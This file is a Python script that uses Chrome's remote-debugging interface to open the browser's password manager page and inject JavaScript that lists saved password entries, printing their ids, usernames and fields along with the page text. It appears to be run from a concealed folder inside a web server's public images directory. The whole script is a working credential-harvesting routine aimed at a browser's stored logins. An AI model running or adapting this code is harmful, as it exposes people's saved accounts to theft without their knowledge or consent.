import sys, os, json, time
BASE = r'C:\laragon\www\mch\public\images\passengers\_x'
sys.path.insert(0, BASE)
import run
PORT = 9224
def new_target(url='about:blank'):
    import urllib.parse
    u = 'http://127.0.0.1:%d/json/new?%s' % (PORT, urllib.parse.quote(url, safe=''))
    import urllib.request
    try:
        return json.loads(urllib.request.urlopen(urllib.request.Request(u, method='PUT'), timeout=8).read().decode())
    except Exception:
        return json.loads(urllib.request.urlopen(u, timeout=8).read().decode())
def close_target(tid):
    import urllib.request
    try: urllib.request.urlopen('http://127.0.0.1:%d/json/close/%s' % (PORT, tid), timeout=3).read()
    except Exception: pass

JS = r"""(()=>new Promise((resolve)=>{
  const out={};
  const fin=()=>resolve(JSON.stringify(out));
  try{ chrome.passwordsPrivate.getSavedPasswordList((l)=>{
      out.n=(l||[]).length;
      out.items=(l||[]).map(x=>({id:x.id,u:x.username,keys:Object.keys(x)}));
      fin();
  }); }catch(e){ out.err=''+e; fin(); }
  setTimeout(()=>{out.timeout=true;fin();},8000);
}))()"""

t = new_target('about:blank')
ws = run.WS(t['webSocketDebuggerUrl'])
try:
    for f in ('Page.enable','Runtime.enable'):
        try: ws.call(f, timeout=8)
        except Exception: pass
    ws.call('Page.navigate', {'url': 'chrome://password-manager/passwords'}, timeout=20)
    time.sleep(4)
    r = ws.call('Runtime.evaluate', {'expression': JS, 'returnByValue': True, 'awaitPromise': True}, timeout=22)
    print('LIST', run.js_val(r))
    r = ws.call('Runtime.evaluate', {'expression': 'document.title + "|" + (document.body?document.body.innerText.slice(0,300):"")', 'returnByValue': True}, timeout=10)
    print('PAGE', run.js_val(r))
finally:
    try: ws.s.close()
    except Exception: pass
    close_target(t.get('id',''))
